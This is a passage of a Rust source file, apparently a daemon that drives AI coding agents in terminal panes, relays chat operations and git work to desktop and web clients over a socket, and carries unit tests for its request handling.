                    "\u{201c}{}\u{201d} shipped; its worktrees have unsaved work: remove them from its page",
                    title.as_deref().unwrap_or(slug)
                );
                let slug = slug.clone();
                self.notify(project, &slug, &summary);
                self.wait(project, effect);
            }
            _ => tracing::warn!("flow: no desktop runs {project}: {effect:?} not done"),
        }
    }
}

impl Daemon {
    /// Close pane `pane` of project `project`'s session, or on its machine,
    /// with no desktop to close it.
    fn close_pane(&mut self, project: &str, pane: &str) {
        if agent_pane::AgentPane::of(pane).machine().is_some() {
            return self.engine.close_machine_pane(pane);
        }
        let Some(session) = self.engine.session(project) else {
            return;
        };
        if let Err(why) = self.engine.herdr.close(&session, pane) {
            tracing::warn!("flow: closing pane {pane}: {why}");
        }
    }

    /// Type to the agent in pane `pane` of project `project`, with no
    /// desktop to type it: on the lines thread (see `line_went`).
    fn type_here(
        &mut self,
        project: &str,
        pane: &str,
        act: crate::chat::drive::Act,
        then: crate::chat::LineFor,
    ) {
        let Some(session) = self.engine.session(project) else {
            return;
        };
        // Its pause is a desktop's to know.
        let key = (project.to_owned(), pane.to_owned());
        let facts = crate::chat::drive::Facts {
            paused: None,
            aside: Some(self.live.heard().aside(&key)),
        };
        let job = lines::Job {
            socket: crate::panes::herdr::socket_path(&session),
            pane: pane.to_owned(),
            act,
            then,
            facts,
        };
        let Some(lines) = &mut self.lines else {
            return;
        };
        (lines.projects).insert(pane.to_owned(), project.to_owned());
        if lines.tx.send(job).is_err() {
            tracing::warn!("flow: the lines thread stopped: nothing more is typed to agents");
        }
    }

    /// What came of a line the daemon typed: logged with its feature, or
    /// kept as not told with its AI work, as a desktop does.
    fn line_went(&mut self, went: lines::Went) {
        use crate::chat::LineFor;
        use crate::features::record_change::RecordChange;
        let lines::Went::Acted {
            pane,
            act,
            then,
            sent,
        } = went
        else {
            if let lines::Went::Ignored(pane) = went {
                tracing::warn!("flow: pane {pane} never took the line typed to it");
                // Said to the next desktop, as a desktop says it.
                let project = self.lines.as_ref().and_then(|l| l.projects.get(&pane));
                if let Some(project) = project.cloned() {
                    self.engine.show_warning(
                        "An agent didn't take the line typed to it: press Enter in its tab".into(),
                    );
                    self.said(&project);
                }
            }
            return;
        };
        self.sync();
        if matches!(then, LineFor::Chat) {
            return self.chat_went(&pane, act, sent);
        }
        let sent = sent.map(drop);
        let (project, slug, line) = match (then, sent) {
            (
                LineFor::Said {
                    log: Some((p, s)),
                    done,
                    ..
                },
                Ok(()),
            ) => (p, s, done),
            (
                LineFor::Said {
                    log: Some((p, s)),
                    failed,
                    ..
                },
                Err(why),
            ) => (p, s, format!("{failed}: {why}")),
            (LineFor::Told(told), Err(why)) => {
                tracing::warn!("flow: a line to the agent in pane {pane}: {why}");
                return self
                    .engine
                    .told_failed(&told, crate::ai_work::Via::Pane, &why);
            }
            (_, Err(why)) => {
                return tracing::warn!("flow: a line to the agent in pane {pane}: {why}");
            }
            (_, Ok(())) => return,
        };
        self.engine
            .change_record(&project, &slug, RecordChange::Log { line });
        self.said(&project);
        self.mirror();
    }
}

impl Daemon {
    /// Do `op` to the agent in pane `pane` of project `project`, for a
    /// client's chat: by the desktop running the project's flow, which
    /// holds its chat, else here.
    fn chat(&mut self, project: &str, pane: String, op: ChatOp) -> Reply {
        use crate::chat::drive::{self, Act as Drive};
        use crate::panes::herdr::AgentStatus;
        use engine::refused;
        if let ChatOp::Drive(act) = &op
            && let Err(refusal) = drive::given(act)
        {
            return refused(refusal.said, Level::Warning);
        }
        let done = |value| Reply::Done {
            value,
            said: Vec::new(),
            changed: Vec::new(),
        };
        if let Some((id, _)) = self.state.runner(project) {
            let effect = match op {
                ChatOp::Drive(act) => engine::Effect::Drive {
                    pane,
                    act,
                    then: crate::chat::LineFor::Chat,
                },
                op => engine::Effect::Chat { pane, op },
            };
            self.state.say(id, effect);
            return done(serde_json::Value::Null);
        }
        if self.lines.is_none() {
            return refused("The flow daemon can't type to agents".into(), Level::Error);
        }
        let key = (project.to_owned(), pane.clone());
        match op {
            ChatOp::Drive(act) => self.type_here(project, &pane, act, crate::chat::LineFor::Chat),
            ChatOp::Answer {
                ask,
                reply,
                answers,
            } => {
                if !self.live.heard().answer(&key, &ask, reply, answers) {
                    return refused("It was answered already".into(), Level::Warning);
                }
            }
            ChatOp::CompactSend { text } => {
                let text = text.trim().to_owned();
                if text.is_empty() {
                    return refused("Nothing to send".into(), Level::Warning);
                }
                let status = (self.facts(project)).and_then(|f| f.agents.get(&pane).copied());
                let why = match status {
                    None => Some("its agent is gone"),
                    Some(AgentStatus::Working) => {
                        Some("the agent is still working; compact once it is done")
                    }
                    Some(AgentStatus::Blocked) => Some("the agent waits on an answer first"),
                    Some(_) => None,
                };
                if let Some(why) = why {
                    return refused(format!("Couldn't compact: {why}"), Level::Warning);
                }
                let held =
                    crate::chat::compact_send::Held::new(text.clone(), text, Vec::new(), true);
                if let Err(why) = self.live.heard().hold(key, held) {
                    return refused(format!("Couldn't compact: {why}"), Level::Warning);
                }
                self.type_here(project, &pane, Drive::Compact, crate::chat::LineFor::Chat);
            }
            ChatOp::TakeBack => {
                return match self.live.heard().take_back(&key) {
                    Some(words) => done(acted::answer::<acted::ChatTakeBack>(Some(words))),
                    None => refused("No reply waits for the compact".into(), Level::Warning),
                };
            }
        }
        done(serde_json::Value::Null)
    }

    /// What pane `pane` of project `project` says for a web client's chat:
    /// what the daemon holds of it, with what the desktop running the
    /// project's flow holds over it.
    fn chat_of(&mut self, project: String, pane: String) -> Reply {
        let mut chat = self.live.heard().chat_of(&(project.clone(), pane.clone()));
        let desktop = (self.state.runner(&project)).and_then(|(_, facts)| facts.chats.get(&pane));
        if let Some(serde_json::Value::Object(desktop)) = desktop {
            for (name, value) in desktop {
                chat[name] = value.clone();
            }
        }
        Reply::Chat { chat }
    }

    /// What came of `act`, typed by the daemon to pane `pane` for a
    /// client's chat: a side question followed, what failed said.
    fn chat_went(
        &mut self,
        pane: &str,
        act: crate::chat::drive::Act,
        sent: Result<crate::chat::drive::Done, String>,
    ) {
        use crate::chat::drive::{Act as Drive, Done};
        let Some(project) = (self.lines.as_ref())
            .and_then(|l| l.projects.get(pane))
            .cloned()
        else {
            return;
        };
        let key = (project.clone(), pane.to_owned());
        let why = match (act, sent) {
            (Drive::Line(line), Ok(_)) => {
                let question = crate::chat::btw::question(&line).map(str::to_owned);
                let session = self.engine.session(&project);
                if let (Some(question), Some(session)) = (question, session) {
                    let socket = crate::panes::herdr::socket_path(&session);
                    self.live.follow_side(key, socket, question);
                }
                return;
            }
            (_, Ok(Done::WriteIt)) => return self.live.heard().write_it(key),
            (_, Ok(Done::Sent)) => return,
            (Drive::Line(_), Err(why)) => format!("Not sent: {why}"),
            (Drive::Compact, Err(why)) => {
                let held = self.live.heard().take_back(&key);
                match held {
                    Some(words) => format!("Couldn't compact: {why}; your reply was: {words}"),
                    None => format!("Couldn't compact: {why}"),
                }
            }
            (Drive::Mode { want }, Err(why)) => {
                format!("Couldn't switch the agent to {want}: {why}")
            }
            (Drive::Model(to), Err(why)) => format!("Couldn't switch the agent to {to}: {why}"),
            (Drive::Effort(_), Err(why)) => format!("Couldn't set the effort: {why}"),
            (Drive::AutoApprove(_), Err(why)) => format!("Couldn't switch auto-approve: {why}"),
            (Drive::Pick(row), Err(why)) => format!("Couldn't pick {row}: {why}"),
            (Drive::Search { .. }, Err(why)) => format!("Couldn't search: {why}"),
            (Drive::Open(_) | Drive::Answer(_), Err(why)) => format!("Not sent: {why}"),
        };
        tracing::warn!("flow: pane {pane}: {why}");
        self.live.heard().tell(key, why);
    }
}

/// Take the results of the flow's work off the thread, as they come.
fn jobs_done(
    done: calloop::channel::Channel<crate::features::Done>,
    (links, work): MachineEvents,
    state: &Arc<Mutex<Daemon>>,
) {
    use calloop::{EventLoop, channel::Event};
    let mut events = match EventLoop::<()>::try_new() {
        Ok(events) => events,
        Err(err) => return tracing::error!("flow: taking work's results: {err}"),
    };
    let taken = state.clone();
    let inserted = events.handle().insert_source(done, move |event, _, _| {
        let Event::Msg(done) = event else { return };
        let Ok(mut daemon) = taken.lock() else { return };
        daemon.sync();
        let done = match done {
            crate::features::Done::Github(round) => return daemon.github_done(*round),
            done => done,
        };
        let probed = match &done {
            crate::features::Done::Probed { project, slug, .. } => {
                Some((project.clone(), slug.clone()))
            }
            _ => None,
        };
        match daemon.engine.daemon_done(done) {
            Ok(project) => {
                match project.is_empty() {
                    true => daemon.said_anywhere(),
                    false => daemon.said(&project),
                }
                daemon.mirror();
                // What it read, kept with what it didn't read this time.
                if let Some((project, slug)) = probed
                    && let Some(probe) = daemon
                        .engine
                        .view
                        .features
                        .last_probe(&project, &slug)
                        .cloned()
                {
                    let reply = || Reply::Probed {
                        project: project.clone(),
                        slug,
                        probe: Box::new(probe),
                    };
                    daemon.state.tell(&project, reply);
                }
            }
            Err(_) => tracing::warn!("flow: a result of work the daemon doesn't take"),
        }
    });
    if let Err(err) = inserted {
        return tracing::error!("flow: taking work's results: {err}");
    }
    let linked = state.clone();
    let inserted = events.handle().insert_source(links, move |event, _, _| {
        let Event::Msg((_, serial, event)) = event else {
            return;
        };
        let Ok(mut daemon) = linked.lock() else {
            return;
        };
        daemon.sync();
        daemon.engine.flow_link_event(serial, event);
        daemon.said_anywhere();
    });
    if let Err(err) = inserted {
        return tracing::error!("flow: taking what links come to: {err}");
    }
    let worked = state.clone();
    let inserted = events.handle().insert_source(work, move |event, _, _| {
        let Event::Msg((id, event)) = event else {
            return;
        };
        let Ok(mut daemon) = worked.lock() else {
            return;
        };
        daemon.sync();
        let project = match &event {
            WorkEvent::Started { project, .. } | WorkEvent::Pulled { project, .. } => {
                Some(project.clone())
            }
            WorkEvent::NotTold { told, .. } => Some(told.project.clone()),
            _ => None,
        };
        daemon.engine.machine_work_event(&id, event);
        match project {
            Some(project) => daemon.said(&project),
            None => daemon.said_anywhere(),
        }
        daemon.mirror();
    });
    if let Err(err) = inserted {
        return tracing::error!("flow: taking what machines' work comes to: {err}");
    }
    while events.dispatch(None, &mut ()).is_ok() {}
}

/// What the flow's links to other machines and their work say.
type MachineEvents = (
    calloop::channel::Channel<(String, u64, crate::machines::LinkEvent)>,
    calloop::channel::Channel<(String, WorkEvent)>,
);

/// The writer of the projects' files. Apart from `Daemon`, whose lock long
/// work may hold.
static KEEPER: Mutex<crate::projects::keeper::Keeper> =
    Mutex::new(crate::projects::keeper::Keeper::new());

/// Save or remove a project's file, as `request` asks.
pub(crate) fn keep(request: &Request) -> Result<crate::projects::keeper::Kept, String> {
    (KEEPER.lock().unwrap_or_else(PoisonError::into_inner))
        .done(&crate::projects::data_dir(), request)
}

/// Answer connection `id`'s requests until it ends.
fn connection(id: u64, stream: Stream, state: &Mutex<Daemon>, path: &Path) {
    /// Counts the connection in `CONNECTIONS` while it is open.
    struct Open;
    impl Drop for Open {
        fn drop(&mut self) {
            CONNECTIONS.fetch_sub(1, std::sync::atomic::Ordering::Relaxed);
        }
    }
    CONNECTIONS.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let _open = Open;
    let Ok(read) = stream.try_clone() else {
        return;
    };
    let mut out = stream;
    let mut kind = ClientKind::Desktop;
    // Made on the connection's first git work: it writes what that comes
    // to on a stream of its own, one line at a time.
    let mut worker: Option<crate::git::work::Worker> = None;
    for line in BufReader::new(read).lines() {
        let Ok(line) = line else { break };
        let mut saved = None;
        let reply = match serde_json::from_str::<Request>(&line) {
            Err(err) => Reply::Error {
                why: format!("bad request: {err}"),
            },
            Ok(Request::Quit) => {
                tracing::info!("flow: told to quit");
                let _ = std::fs::remove_file(path);
                let _ = writeln!(out, "{}", json(&Reply::Subscribed));
                std::process::exit(0);
            }
            // Off the lock: a window waits for each of these.
            Ok(request @ (Request::SaveProject { .. } | Request::ForgetProject { .. })) => {
                match keep(&request) {
                    Ok(kept) => {
                        if kept == crate::projects::keeper::Kept::Saved {
                            saved = match request {
                                Request::SaveProject { save } => Some((save.project.id, false)),
                                Request::ForgetProject { project, .. } => Some((project, true)),
                                _ => None,
                            };
                        }
                        Reply::Kept { kept }
                    }
                    Err(why) => Reply::Error { why },
                }
            }
            Ok(Request::Git { work }) => {
                if worker.is_none() {
                    let Ok(write) = out.try_clone() else { break };
                    worker = Some(git_worker(write));
                }
                if let Some(worker) = &worker {
                    worker.run(*work);
                }
                continue;
            }
            // Read off the lock: git may take a while.
            Ok(Request::DiffOf {
                project,
                slug,
                repo,
                file,
            }) => {
                let held = state.lock().ok().and_then(|mut daemon| {
                    let held = engine::Engine::commanded(&mut daemon.state, &project, &slug, false);
                    held.ok()?;
                    daemon.engine.feature(&project, &slug).cloned()
                });
                match held {
                    Some(feature) => Reply::Diff {
                        diff: Box::new(crate::features::stages::code_review_flow::diff_of(
                            &feature,
                            &crate::projects::Store::load().0,
                            repo.as_deref(),
                            file.as_deref(),
                        )),
                    },
                    None => Reply::Error {
                        why: format!("No feature {slug} in {project}"),
                    },
                }
            }
            Ok(request) => {
                let Ok(mut daemon) = state.lock() else { break };
                match request {
                    Request::Hello {
                        protocol,
                        display,
                        kind: said,
                    } => {
                        kind = said;
                        if protocol != PROTOCOL {
                            tracing::info!("flow: a desktop speaks protocol {protocol}");
                        }
                        if let Some(display) = display {
                            let kept = serde_json::to_vec(&display).map_err(|e| e.to_string());
                            if let Some(path) = display_path()
                                && let Err(err) = kept.and_then(|bytes| {
                                    std::fs::write(path, bytes).map_err(|e| e.to_string())
                                })
                            {
                                tracing::warn!("flow: keeping the display: {err}");
                            }
                            daemon.engine.display(display);
                        }
                        Reply::Hello {
                            protocol: PROTOCOL,
                            boot: daemon.state.boot,
                            build: build(),
                            version: env!("CARGO_PKG_VERSION").to_owned(),
                        }
                    }
                    Request::Load { project } => match daemon.state.load(&project) {
                        Ok(features) => Reply::Loaded {
                            features,
                            problems: daemon.state.problems(&project),
                            moved: store::take_moved(),
                        },
                        Err(why) => Reply::Error { why },
                    },
                    Request::Subscribe { projects } => {
                        let reply = daemon.state.subscribe(id, &out, projects);
                        if let Some(s) = daemon.state.subscribers.iter_mut().find(|s| s.id == id) {
                            s.kind = kind;
                        }
                        // Answered under the lock: nothing told to the new
                        // subscriber may come before its `Subscribed`.
                        if writeln!(out, "{}", json(&reply)).is_err() {
                            break;
                        }
                        if kind == ClientKind::Web {
                            daemon.state.tell_web_again(id);
                        }
                        continue;
                    }
                    Request::Command { project, slug, act } => {
                        daemon.command(&project, &slug, act, kind)
                    }
                    Request::View { project, known } => daemon.view(&project, known),
                    Request::Chat { project, pane } => daemon.chat_of(project, pane),
                    Request::RetryMachine { name } => {
                        daemon.engine.retry_flow_link(&name);
                        Reply::Subscribed
                    }
                    Request::Lease { project, slug, ask } => daemon.lease(&project, &slug, ask),
                    Request::Settings { project } => daemon.settings(&project),
                    Request::SetSettings {
                        project,
                        settings,
                        base,
                    } => daemon.set_settings(&project, *settings, base),
                    Request::HomeSetup { project, ask } => daemon.home_setup(&project, ask),
                    Request::RunCommands { project, ask } => daemon.run_commands(&project, ask),
                    Request::RunStanding { project } => daemon.run_standing(&project),
                    Request::RunConsole { project, only } => daemon.run_console(&project, &only),
                    Request::HomeDraft { project, agent } => daemon.draft_home(&project, &agent),
                    Request::LiveHooks { ask } => {
                        match crate::agents::integrations::live_hooks::answer(ask) {
                            Ok(value) => Reply::Done {
                                value,
                                said: Vec::new(),
                                changed: Vec::new(),
                            },
                            Err(why) => Reply::Refused {
                                why,
                                level: Level::Error,
                            },
                        }
                    }
                    Request::Review { ask } => {
                        let now = crate::sys::clock::now_secs();
                        match crate::git::repos::review::answer(None, ask, now) {
                            Ok(review) => Reply::Done {
                                value: serde_json::to_value(review).unwrap_or_default(),
                                said: Vec::new(),
                                changed: Vec::new(),
                            },
                            Err(why) => Reply::Error { why },
                        }
                    }
                    Request::Facts { facts } => {
                        if let Some(s) = daemon.state.subscribers.iter_mut().find(|s| s.id == id) {
                            s.facts = Some(*facts);
                        }
                        continue;
                    }
                    Request::Showing { projects } => {
                        daemon.showing(id, projects);
                        continue;
                    }
                    Request::RefreshGithub { project, pulls } => {
                        daemon.rounds.client_asked(&project, pulls, Instant::now());
                        continue;
                    }
                    Request::Quit
                    | Request::Git { .. }
                    | Request::DiffOf { .. }
                    | Request::SaveProject { .. }
                    | Request::ForgetProject { .. } => unreachable!(),
                }
            }
        };
        let sent = writeln!(out, "{}", json(&reply));
        // Even if the client went away meanwhile: the others are there.
        if let Some((project, forgotten)) = saved
            && let Ok(mut daemon) = state.lock()
        {
            if forgotten {
                daemon.runs_forget(&project);
            }
            daemon.engine.projects_changed();
            daemon.tell_everyone(Reply::Project { project });
        }
        if sent.is_err() {
            break;
        }
    }
    if let Ok(mut daemon) = state.lock() {
        daemon.state.subscribers.retain(|s| s.id != id);
    }
}

/// A worker doing a connection's git work, writing what it comes to on
/// `write` (`Request::Git`); what runs in each repository is written too,
/// as it changes, while the worker or its work is there.
fn git_worker(write: Stream) -> crate::git::work::Worker {
    use crate::git::repos::RepoEvent;
    let write = std::sync::Arc::new(Mutex::new(write));
    let say = move |write: &Mutex<Stream>, event: RepoEvent| {
        let line = json(&Reply::Git {
            event: Box::new(event),
        });
        let mut write = write.lock().unwrap_or_else(PoisonError::into_inner);
        writeln!(write, "{line}")
    };
    // Held by the worker alone: once its connection and work are gone,
    // so is this.
    let turns = std::sync::Arc::downgrade(&write);
    let spawned = std::thread::Builder::new()
        .name("git turns".into())
        .spawn(move || {
            let mut told = Vec::new();
            while let Some(write) = turns.upgrade() {
                let now = crate::git::runner::turns();
                if now != told {
                    told = now.clone();
                    if say(&write, RepoEvent::Turns(now)).is_err() {
                        return;
                    }
                }
                drop(write);
                std::thread::sleep(Duration::from_millis(500));
            }
        });
    if let Err(err) = spawned {
        tracing::warn!("flow: watching git turns: {err}");
    }
    crate::git::work::Worker::new(std::sync::Arc::new(move |event| {
        // Gone: what is left of its work still runs, told to no one.
        let _ = say(&write, event);
    }))
}

fn json(reply: &Reply) -> String {
    serde_json::to_string(reply).unwrap_or_else(|err| {
        serde_json::json!({ "error": { "why": err.to_string() } }).to_string()
    })
}

#[cfg(test)]
impl Daemon {
    /// One whose files are under `root`, and a client hearing all it says
    /// of no project of its own.
    pub(crate) fn in_test(root: PathBuf) -> (Self, Stream) {
        let mut daemon = Self {
            state: State::new(Some(root), 1),
            engine: engine::Engine::new(Box::new(engine::Fake::default())),
            synced: None,
            settings_at: settings_changed(),
            listed: None,
            notifier: None,
            pusher: None,
            kept_read: BTreeSet::new(),
            settings_files: Default::default(),
            settings_broken: BTreeSet::new(),
            idle_since: None,
            lines: None,
            live: Default::default(),
            rounds: Default::default(),
        };
        let (here, there) = Stream::pair().unwrap();
        daemon.state.subscribe(1, &here, Vec::new());
        (daemon, there)
    }

    /// Its client shows project `project`.
    pub(crate) fn show_in_test(&mut self, project: &str) {
        self.state.subscribers[0].projects.insert(project.into());
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn git_work_asked_on_a_connection_is_told_on_it() {
        let t = std::env::temp_dir().join(format!("gerdr-git-link-{}", std::process::id()));
        let (daemon, _client) = Daemon::in_test(t.clone());
        let state = Mutex::new(daemon);
        let (desk, there) = Stream::pair().unwrap();
        let path = t.join("flow.sock");
        std::thread::scope(|scope| {
            scope.spawn(|| connection(9, there, &state, &path));
            let mut link = desk.try_clone().unwrap();
            let work = crate::git::work::Work::Status {
                dirs: vec![t.clone()],
            };
            crate::flow::client::git_ask(&mut link, &work).unwrap();
            // Other tests' turns may be told first.
            let mut lines = BufReader::new(desk.try_clone().unwrap()).lines();
            let told = lines.find_map(|line| match serde_json::from_str(&line.ok()?).ok()? {
                Reply::Git { event } if crate::git::work::ends_work(&event) => Some(*event),
                _ => None,
            });
            desk.shutdown(std::net::Shutdown::Both).unwrap();
            assert!(matches!(
                told,
                Some(crate::git::repos::RepoEvent::Status { ref asked, .. })
                    if asked == std::slice::from_ref(&t)
            ));
        });
        let _ = std::fs::remove_dir_all(&t);
    }

    #[test]
    fn a_web_client_subscribing_hears_subscribed_before_the_kept_messages() {
        let t = std::env::temp_dir().join(format!("gerdr-web-sub-{}", std::process::id()));
        let (mut daemon, _client) = Daemon::in_test(t.clone());
        daemon.state.tell_web(&engine::Effect::Say {
            text: "kept".into(),
            level: crate::ui::toast::Level::Info,
            button: None,
        });
        let state = Mutex::new(daemon);
        let (web, there) = Stream::pair().unwrap();
        let path = t.join("flow.sock");
        std::thread::scope(|scope| {
            scope.spawn(|| connection(9, there, &state, &path));
            let mut link = web.try_clone().unwrap();
            for ask in [
                Request::Hello {
                    protocol: PROTOCOL,
                    display: None,
                    kind: ClientKind::Web,
                },
                Request::Subscribe { projects: vec![] },
            ] {
                writeln!(link, "{}", serde_json::to_string(&ask).unwrap()).unwrap();
            }
            let mut lines = BufReader::new(web.try_clone().unwrap()).lines();
            let mut next =
                || serde_json::from_str::<Reply>(&lines.next().unwrap().unwrap()).unwrap();
            assert!(matches!(next(), Reply::Hello { .. }));
            assert!(matches!(next(), Reply::Subscribed));
            assert!(matches!(next(), Reply::Said { .. }));
            web.shutdown(std::net::Shutdown::Both).unwrap();
        });
        let _ = std::fs::remove_dir_all(&t);
    }

    /// Each kind asked over a connection comes to its own answer, or to why
    /// not: never to a reply it doesn't read (ADR 0038). Those that read or
    /// write the user's own files (projects, review, live hooks) are left
    /// to `ask`'s own tests.
    #[test]
    fn every_kind_asked_comes_to_its_answer() {
        use super::ask::{self, Failed};
        use crate::projects::run_commands::Ask as Run;
        let t = std::env::temp_dir().join(format!("gerdr-ask-{}", std::process::id()));
        let (daemon, _client) = Daemon::in_test(t.clone());
        let state = Mutex::new(daemon);
        let (desk, there) = Stream::pair().unwrap();
        let path = t.join("flow.sock");
        let read = |failed: &Failed| {
            let why = failed.why();
            !why.contains("unexpected") && !why.starts_with("gerdr couldn't read")
        };
        let time = Duration::from_secs(5);
        std::thread::scope(|scope| {
            scope.spawn(|| connection(9, there, &state, &path));
            let mut conn = client::Conn::for_test(desk.try_clone().unwrap());
            let p = || "p".to_owned();
            let loaded = conn.ask(ask::Load { project: p() }, time).unwrap();
            assert!(loaded.features.is_empty());
            let view = conn.ask(ask::View { project: p(), known: 0 }, time);
            assert!(view.as_ref().is_ok_and(|v| v.live.is_some()), "{view:?}");
            let held = conn.ask(ask::SettingsOf { project: p() }, time);
            let stamp = held.as_ref().map(|h| h.stamp.clone()).unwrap_or_default();
            assert!(held.is_ok() || held.as_ref().is_err_and(read), "{held:?}");
            let set = ask::SetSettings {
                project: p(),
                settings: Default::default(),
                base: Some(stamp),
            };
            let set = conn.ask(set, time);
            assert!(set.is_ok() || set.as_ref().is_err_and(read), "{set:?}");
            let standing = conn.ask(ask::RunStanding { project: p() }, time);
            assert!(standing.is_ok() || standing.as_ref().is_err_and(read), "{standing:?}");
            let console = conn.ask(ask::RunConsole { project: p(), only: "api".into() }, time);
            assert!(console.as_ref().is_err_and(read), "{console:?}");
            let closing = ask::RunCommands { project: p(), ask: Run::Closing { pane: "w1:p1".into() } };
            assert_eq!(conn.ask(closing, time), Ok(()));
            let home = ask::HomeSetup { project: p(), ask: crate::projects::home_setup::Ask::Standing };
            let home = conn.ask(home, time);
            assert!(home.is_ok() || home.as_ref().is_err_and(read), "{home:?}");
            let draft = conn.ask(ask::HomeDraft { project: p(), agent: "codex".into() }, time);
            assert!(matches!(draft, Err(Failed::Refused { .. })), "{draft:?}");
            let diff = ask::DiffOf { project: p(), slug: "s".into(), repo: None, file: None };
            let diff = conn.ask(diff, time);
            assert!(matches!(diff, Err(Failed::NotDone(ref why)) if read(&Failed::NotDone(why.clone()))), "{diff:?}");
            let chat = conn.ask(ask::ChatOf { project: p(), pane: "w1:p1".into() }, time);
            assert!(chat.is_ok() || chat.as_ref().is_err_and(read), "{chat:?}");
            desk.shutdown(std::net::Shutdown::Both).unwrap();
            let down = conn.ask(ask::Load { project: p() }, time);
            assert!(matches!(down, Err(Failed::Down(_))), "{down:?}");
        });
        let _ = std::fs::remove_dir_all(&t);
    }

    fn feature(project: &str, slug: &str) -> Feature {
        Feature {
            project: project.into(),
            slug: slug.into(),
            title: slug.into(),
            ..Default::default()
        }
    }

    fn root() -> PathBuf {
        let dir = std::env::temp_dir().join(format!(
            "gerdr-flow-test-{}-{:?}",
            std::process::id(),
            std::thread::current().id()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        dir
    }

    #[test]
    fn a_doc_written_with_no_record_changing_changes_the_view() {
        let t = std::env::temp_dir().join(format!("gerdr-files-changed-{}", std::process::id()));
        let docs = t.join("a/drafts");
        std::fs::create_dir_all(&docs).unwrap();
        std::fs::write(t.join("a/plan.md"), "one").unwrap();
        let before = files_changed(&t, 3);
        assert!(before.is_some());
        std::thread::sleep(Duration::from_millis(20));
        std::fs::write(docs.join("plan.md"), "two").unwrap();
        assert!(files_changed(&t, 3) > before);
        assert_eq!(files_changed(&t.join("none"), 3), None);
        std::fs::remove_dir_all(&t).unwrap();
    }

    #[test]
    fn what_the_flow_asks_goes_to_the_first_desktop_showing_the_project() {
        let mut state = State::new(Some(root()), 1);
        let (a, a_read) = Stream::pair().unwrap();
        let (b, b_read) = Stream::pair().unwrap();
        state.subscribe(1, &a, vec!["p".into()]);
        state.subscribe(2, &b, vec!["p".into()]);
        state.subscribe(3, &b, vec!["p".into()]);
        let shows = |p: &str| {
            Some(engine::PaneFacts {
                shown: Some(p.into()),
                ..Default::default()
            })
        };
        state.subscribers[0].facts = shows("q");
        state.subscribers[1].facts = shows("p");
        state.subscribers[2].facts = shows("p");
        let (id, _) = state.runner("p").unwrap();
        assert_eq!(id, 2);
        state.say(id, engine::Effect::CheckCards);
        drop((state, a, b));
        let mut lines = BufReader::new(b_read).lines();
        let said = serde_json::from_str(&lines.next().unwrap().unwrap()).unwrap();
        assert!(
            matches!(said, Reply::Said { effect, .. } if matches!(*effect, engine::Effect::CheckCards))
        );
        assert!(lines.next().is_none(), "said twice");
        assert!(BufReader::new(a_read).lines().next().is_none());
    }

    #[test]
    fn what_the_flow_has_under_way_goes_to_each_desktop_once_per_change() {
        let mut daemon = Daemon {
            state: State::new(Some(root()), 1),
            engine: engine::Engine::new(Box::new(engine::Fake::default())),
            synced: None,
            // As read: a tick doesn't read this user's settings.
            settings_at: settings_changed(),
            listed: None,
            notifier: None,
            pusher: None,
            kept_read: BTreeSet::new(),
            settings_files: Default::default(),
            settings_broken: BTreeSet::new(),
            idle_since: None,
            lines: None,
            live: Default::default(),
            rounds: Default::default(),
        };
        let (a, a_read) = Stream::pair().unwrap();
        daemon.state.subscribe(1, &a, vec!["p".into()]);
        let busy = crate::features::Busy {
            project: "p".into(),
            slug: "a".into(),
            job: crate::features::Job::Graph,
            repo: None,
            what: "Building code graphs".into(),
        };
        daemon.engine.jobs.running.busy.push(busy.clone());
        daemon.mirror();
        let started = daemon.state.mirror.busy[0].1;
        daemon.mirror();
        // A later subscriber has it too, as it is.
        let (b, b_read) = Stream::pair().unwrap();
        daemon.state.subscribe(2, &b, vec!["q".into()]);
        daemon.mirror();
        daemon.engine.jobs.running.busy.clear();
        daemon.mirror();
        drop((daemon, a, b));
        let read = |r: Stream| -> Vec<crate::features::Mirror> {
            (BufReader::new(r).lines())
                .map(|l| match serde_json::from_str(&l.unwrap()).unwrap() {
                    Reply::Mirror { mirror } => *mirror,
                    other => panic!("not a mirror: {other:?}"),
                })
                .collect()
        };
        let a = read(a_read);
        assert_eq!(a.len(), 2, "sent once per change");
        assert_eq!(a[0].busy, vec![(busy.clone(), started)]);
        assert!(a[1].busy.is_empty());
        let b = read(b_read);
        assert_eq!(b.len(), 2);
        assert_eq!(b[0].busy, vec![(busy, started)]);
    }

    #[test]
    fn an_agents_ask_of_its_sandbox_is_answered_and_told_the_desktop() {
        let mut daemon = Daemon {
            state: State::new(Some(root()), 1),
            engine: engine::Engine::new(Box::new(engine::Fake::default())),
            synced: None,
            settings_at: settings_changed(),
            listed: None,
            notifier: None,
            pusher: None,
            kept_read: BTreeSet::new(),
            settings_files: Default::default(),
            settings_broken: BTreeSet::new(),
            idle_since: None,
            lines: None,
            live: Default::default(),
            rounds: Default::default(),
        };
        let Reply::Accepted { .. } = daemon.state.put(feature("p", "a"), None) else {
            panic!("new feature refused");
        };
        let ask = |run| Act::SandboxRun {
            run,
            by_agent: true,
        };
        use crate::features::stages::gerdr_sandbox::{Asked, SandboxAct, StopFor};
        // Nothing to run: why comes back to print, none of it to the agent's
        // connection.
        let Reply::Done { value, said, .. } =
            daemon.command("p", "a", ask(SandboxAct::Start), ClientKind::Desktop)
        else {
            panic!();
        };
        assert!(said.is_empty(), "{said:?}");
        let answer: Result<Asked, String> = serde_json::from_value(value).unwrap();
        assert_eq!(
            answer,
            Err("Say what the sandbox runs: Edit commands on its page".into())
        );
        // Only start and restart.
        let stop = SandboxAct::Stop {
            what: StopFor::Stop,
        };
        let Reply::Done { value, .. } = daemon.command("p", "a", ask(stop), ClientKind::Desktop)
        else {
            panic!();
        };
        let answer: Result<Asked, String> = serde_json::from_value(value).unwrap();
        assert!(answer.is_err_and(|why| why.contains("only start or restart")));
    }

    #[test]
    fn a_command_answers_what_it_did_for_the_desktop_that_sent_it() {
        let mut daemon = Daemon {
            state: State::new(Some(root()), 1),
            engine: engine::Engine::new(Box::new(engine::Fake::default())),
            synced: None,
            // As read: a tick doesn't read this user's settings.
            settings_at: settings_changed(),
            listed: None,
            notifier: None,
            pusher: None,
            kept_read: BTreeSet::new(),
            settings_files: Default::default(),
            settings_broken: BTreeSet::new(),
            idle_since: None,
            lines: None,
            live: Default::default(),
            rounds: Default::default(),
        };
        let mut f = feature("p", "a");
        f.fresh_fixes = false;
        let Reply::Accepted { version } = daemon.state.put(f, None) else {
            panic!("new feature refused");
        };
